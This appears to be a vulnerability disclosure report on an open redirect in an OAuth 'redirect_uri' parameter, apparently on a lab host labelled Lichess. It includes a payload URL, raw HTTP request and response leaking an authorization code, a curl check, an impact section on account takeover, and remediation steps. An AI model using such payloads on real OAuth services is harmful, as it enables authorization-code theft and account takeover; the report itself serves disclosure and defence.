## Title
Open Redirect / OAuth Authorization Code Theft via `redirect_uri` - Lichess (`manipulating.pwnedbox.site`)

## Description
**Affected URL:** https://manipulating.pwnedbox.site/

**Affected Parameter / Field:** `redirect_uri` (GET query parameter on `/oauth/complete`)  

**Vulnerability Type:** Unvalidated Redirects and Forwards (Open Redirect) / OAuth Authorization Code Leakage

An **Open Redirect** vulnerability exists in the `redirect_uri` GET parameter on the `/oauth/complete` endpoint of **Lichess** (`https://manipulating.pwnedbox.site/oauth/complete?redirect_uri=...`). When a user authorizes an OAuth application (`client_id=lichess4545`), the server issues a `302 Found` redirect to the `redirect_uri` value with the sensitive OAuth `code` and `state` parameters appended in the query string.

Because `/oauth/complete` does not validate that `redirect_uri` matches the pre-registered callback URL (`https://manipulating.pwnedbox.site/auth/lichess/`), an attacker can supply an arbitrary external domain (such as `https://bing.com`), causing the server to redirect the victim off-site and leak their OAuth authorization `code` in the `Location` header and browser `Referer`.

## Steps to Reproduce
1. Initiate the OAuth authorization flow at `https://manipulating.pwnedbox.site/oauth/authorize?client_id=lichess4545&redirect_uri=https://manipulating.pwnedbox.site/auth/lichess/&response_type=code&scope=preference:read&state=1425296aee12` and authorize the application.
2. Intercept the outgoing `GET /oauth/complete?redirect_uri=...` request and replace `redirect_uri` with `https://bing.com` (or send the request directly to `/oauth/complete?redirect_uri=https://bing.com&state=1425296aee12`).
3. Observe that the server responds with `HTTP/2 302 Found` and `Location: https://bing.com?code=<OAUTH_CODE>&state=1425296aee12`, redirecting the browser to `://bing.com` with the victim's OAuth authorization code attached.

## POC (Proof of Concept)
### Payload URL for manipulating.pwnedbox.site
```text
https://manipulating.pwnedbox.site/oauth/complete?redirect_uri=https://bing.com&state=1425296aee12
```

### HTTP Request
```http
GET /oauth/complete?redirect_uri=https://bing.com&state=1425296aee12 HTTP/2
Host: manipulating.pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### HTTP Response
```http
HTTP/2 302 Found
Content-Type: text/html; charset=UTF-8
Location: https://bing.com?code=7060aa5268387c01f1fba&state=1425296aee12
```

### cURL Verification
```bash
curl -i "https://manipulating.pwnedbox.site/oauth/complete?redirect_uri=https://bing.com&state=1425296aee12"
```

## Impact
Because the redirect occurs at the completion of an OAuth authorization flow and appends the victim's `code` parameter to the attacker-controlled URL, this vulnerability escalates beyond a standard phishing Open Redirect into **OAuth Account Takeover**:
* **OAuth Authorization Code Theft:** An attacker can capture the victim's authorization `code` via server logs or the `Referer` header on the external domain and exchange it for an access token to take over the victim's Lichess account.
* **Phishing & Credential Harvesting:** Victims are redirected seamlessly from the trusted `manipulating.pwnedbox.site` domain to an attacker-controlled website.

## Remediation
* **Strict Exact-Match `redirect_uri` Validation:** Validate `redirect_uri` against an exact, pre-registered callback URL allowlist associated with the `client_id` (e.g., `https://manipulating.pwnedbox.site/auth/lichess/`) on both `/oauth/authorize` and `/oauth/complete` before issuing a redirect or generating an authorization code.
* **Bind Authorization Codes to the Validated `redirect_uri`:** Ensure the token exchange endpoint verifies that the `redirect_uri` matches the exact URI used when the authorization code was issued.
